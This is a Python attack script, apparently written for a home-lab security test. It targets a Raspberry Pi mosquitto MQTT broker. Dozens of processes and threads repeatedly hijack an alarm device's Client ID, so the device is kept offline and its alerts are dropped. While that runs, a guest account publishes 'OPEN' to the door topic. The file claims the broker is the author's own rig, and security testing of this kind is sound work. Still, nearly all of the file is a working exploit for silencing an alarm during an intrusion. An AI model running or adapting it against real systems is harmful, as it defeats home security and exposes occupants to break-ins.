#!/usr/bin/env python3
"""silent_intrusion_v3.py. Runs on Mac, targets Pi mosquitto.

Same underlying vulnerability as silent_intrusion_v2.py (duplicate-Client-ID
eviction + QoS-0 drop-while-offline against alarm-device), restructured like
connection_exhaustion.py's CHURN mode: fan out across PROCESSES x
WORKERS_PER_PROC instead of one single-threaded hijacker.

Why fan out at all: a lone hijacker can only reclaim ALARM_CLIENT_ID as fast
as one TLS handshake round-trip after it notices the real device took it
back -- that round-trip IS the exposure window an alert has to land in.
Running many independent squatters (real OS processes, so TLS handshake CPU
work isn't serialized by the GIL) against the same Client ID means several
reconnect attempts are in flight at once; whichever lands first re-evicts
the real device. Time-to-reclaim becomes roughly the minimum of N
independent handshake latencies instead of a single one. Workers don't
coordinate and don't need to -- whether a given eviction came from the real
device or a sibling squatter is irrelevant, either way a guest-controlled
connection holds the identity again moments later.

Heavier than v2: many concurrent TLS handshakes cycling against the broker
for the whole run. Bounded to the intrusion window, same as the other
scripts here -- not a sustained flood, don't leave it running longer than
needed.

Precondition: alarm-device must already be ARMED by the real owner
(household-owner publishes "ARM"; guest cannot do this). This script does
not arm anything.

Run against a broker you are authorized to test (this is our own lab rig).
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process
from multiprocessing.synchronize import Event as EventType
from typing import Any

import paho.mqtt.client as mqtt

BROKER_IP = "192.168.0.16"
HOSTNAME = "pi5mqttserver.local"
PORT = 8883
USER = "guest"
CA_FILE = os.path.expanduser("~/mqtt-ca/ca.crt")

ALARM_CLIENT_ID = os.environ.get("ALARM_CLIENT_ID")
if ALARM_CLIENT_ID:
    ALARM_CLIENT_ID = ALARM_CLIENT_ID.strip().strip("'\"")

DOOR_TOPIC = "smarthome/door/position"
VIEWER_USER = os.environ.get("MQTT_VIEWER_USER", "household-viewer")

PROCESSES = int(os.environ.get("SQUATTER_PROCESSES", str((os.cpu_count() or 4))))
WORKERS_PER_PROC = int(os.environ.get("SQUATTER_WORKERS_PER_PROC", "4"))  # squatter threads per process
STATS_INTERVAL = 2       # seconds between per-process stats
PRE_ARM_CONFIRM_S = 1.5  # settle time after first confirmed hold, before opening the door
PRE_ARM_TIMEOUT_S = 15
INTRUSION_SECONDS = 20


def get_password() -> str:
    """Read the guest password from $MQTT_GUEST_PASSWORD, or prompt for it if unset."""
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid: str, password: str) -> mqtt.Client:
    """paho MQTT 3.1.1 client with TLS + auth."""
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id=cid,
                         clean_session=True,
                         reconnect_on_failure=False)
    client.username_pw_set(USER, password)
    client.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return client


def preflight(password: str) -> bool:
    """Verify TLS + authentication (CONNACK) once before launching the swarm."""
    state: dict[str, Any] = {"conn": None}
    got = threading.Event()

    def on_connect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        state["conn"] = reason_code
        got.set()

    client = make_client("preflight", password)
    client.on_connect = on_connect
    try:
        client.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}", file=sys.stderr, flush=True)
        return False
    client.loop_start()
    try:
        if not got.wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).", file=sys.stderr, flush=True)
        return True
    finally:
        client.loop_stop()
        try:
            client.disconnect()
        except Exception:
            pass


def _squat_worker(password: str, stop: EventType, any_holding: EventType, stats: dict[str, int]) -> None:
    """One squatter: holds ALARM_CLIENT_ID, reconnects the instant it's
    evicted -- by the real device or by a sibling squatter, doesn't matter
    which. reconnect_lock keeps a failed reconnect() from being retried
    concurrently by the on_disconnect callback and this same thread."""
    reconnect_lock = threading.Lock()

    def try_reclaim(client: mqtt.Client) -> None:
        if not reconnect_lock.acquire(blocking=False):
            return
        try:
            stats["attempts"] += 1
            try:
                client.reconnect()
            except Exception:
                stats["failed"] += 1
        finally:
            reconnect_lock.release()

    def on_connect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        if reason_code == 0:
            stats["ok"] += 1
            any_holding.set()

    def on_disconnect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        if stop.is_set():
            return
        stats["evictions"] += 1
        try_reclaim(client)  # fast path: react immediately, no added latency

    client = make_client(ALARM_CLIENT_ID, password)
    client.on_connect = on_connect
    client.on_disconnect = on_disconnect
    client.connect(HOSTNAME, PORT, keepalive=10)
    client.loop_start()

    # Slow backstop only: catches a reconnect() that itself failed outright.
    # The fast path is on_disconnect above; this must not be the primary
    # driver or its own poll latency becomes part of the exposure window.
    while not stop.wait(timeout=0.2):
        if not client.is_connected():
            try_reclaim(client)

    try:
        client.loop_stop()
        client.disconnect()
    except Exception:
        pass


def _run_squat(proc_index: int, password: str, stop: EventType, any_holding: EventType) -> None:
    """Run WORKERS_PER_PROC squatter threads on one process."""
    signal.signal(signal.SIGINT, signal.SIG_IGN)  # Ctrl+C handled by main
    stats: list[dict[str, int]] = [dict(attempts=0, ok=0, failed=0, evictions=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_squat_worker, args=(password, stop, any_holding, s), daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} squatter threads running.", file=sys.stderr, flush=True)
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        a = sum(s["attempts"] for s in stats)
        ok = sum(s["ok"] for s in stats)
        ev = sum(s["evictions"] for s in stats)
        f = sum(s["failed"] for s in stats)
        print(f"[proc {proc_index}] reclaim_attempts={a} connects_ok={ok} "
              f"evictions_seen={ev} reconnect_failed={f}", file=sys.stderr, flush=True)


def viewer_watch(password: str, stop_event: threading.Event) -> None:
    def on_connect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        if reason_code == 0:
            print(f"[viewer] connected as {VIEWER_USER}, watching alarm/info, door/info, door/alert...")
            client.subscribe("smarthome/alarm/info")
            client.subscribe("smarthome/door/info")
            client.subscribe("smarthome/door/alert")
        else:
            print(f"[viewer] CONNACK failed: {reason_code}")

    def on_message(client: mqtt.Client, userdata: Any, msg: Any) -> None:
        print(f"[viewer] t={time.monotonic():.3f} {msg.topic}: {msg.payload.decode('utf-8', errors='replace')}")

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, reconnect_on_failure=True)
    client.username_pw_set(VIEWER_USER, password)
    client.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    client.on_connect = on_connect
    client.on_message = on_message
    client.connect(BROKER_IP, PORT, keepalive=30)
    client.loop_start()
    stop_event.wait()
    client.loop_stop()
    client.disconnect()


def run_door(password: str) -> None:
    client = make_client("", password)  # empty id -> broker assigns, no clash with the squatters
    state: dict[str, Any] = {"event": threading.Event(), "connected": False}

    def on_connect(c: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        state["connected"] = reason_code == 0
        state["event"].set()

    client.on_connect = on_connect
    client.connect(HOSTNAME, PORT, keepalive=30)
    client.loop_start()
    if not state["event"].wait(timeout=5) or not state["connected"]:
        print("[door] guest connect failed")
        client.loop_stop()
        return

    print(f"[timeline] t={time.monotonic():.3f} publishing OPEN to {DOOR_TOPIC}")
    client.publish(DOOR_TOPIC, payload="OPEN", qos=1)

    for remaining in range(INTRUSION_SECONDS, 0, -5):
        print(f"[timeline] door open -- {remaining}s left in this window...")
        time.sleep(min(5, remaining))

    print(f"[timeline] t={time.monotonic():.3f} publishing CLOSED to {DOOR_TOPIC}")
    client.publish(DOOR_TOPIC, payload="CLOSED", qos=1)
    time.sleep(1)
    client.loop_stop()
    client.disconnect()


def main() -> None:
    if not ALARM_CLIENT_ID:
        print("[ABORT] Set ALARM_CLIENT_ID to alarm-device's real Client ID "
              "(check the broker log, e.g. 'esp32c6-alarm-<MAC>').", file=sys.stderr, flush=True)
        sys.exit(1)

    password = get_password()
    viewer_password = os.environ.get("MQTT_VIEWER_PASSWORD")
    total = PROCESSES * WORKERS_PER_PROC

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target        : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" ALARM_CLIENT_ID: {ALARM_CLIENT_ID}", file=sys.stderr, flush=True)
    print(f" Fan-out       : {PROCESSES} procs x {WORKERS_PER_PROC}/proc = {total} squatters", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    any_holding = Event()
    procs = [Process(target=_run_squat, args=(i, password, stop, any_holding)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {PROCESSES} processes up ({total} squatters total).", file=sys.stderr, flush=True)

    viewer_stop = threading.Event()
    viewer_thread = None
    if viewer_password:
        viewer_thread = threading.Thread(target=viewer_watch, args=(viewer_password, viewer_stop), daemon=True)
        viewer_thread.start()
    else:
        print("[info] MQTT_VIEWER_PASSWORD not set -- won't see alarm/info live.", file=sys.stderr, flush=True)

    try:
        print(f"[pre-arm] waiting for at least one squatter to confirm holding '{ALARM_CLIENT_ID}'...",
              file=sys.stderr, flush=True)
        if not any_holding.wait(timeout=PRE_ARM_TIMEOUT_S):
            print("[pre-arm] FAILED -- no squatter ever connected. Aborting WITHOUT opening the door.",
                  file=sys.stderr, flush=True)
        else:
            time.sleep(PRE_ARM_CONFIRM_S)
            print("[pre-arm] confirmed. Proceeding.", file=sys.stderr, flush=True)
            run_door(password)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
    finally:
        stop.set()
        for p in procs:
            p.join(timeout=10)
            if p.is_alive():
                p.terminate()
        viewer_stop.set()
        if viewer_thread:
            viewer_thread.join(timeout=5)


if __name__ == "__main__":
    main()
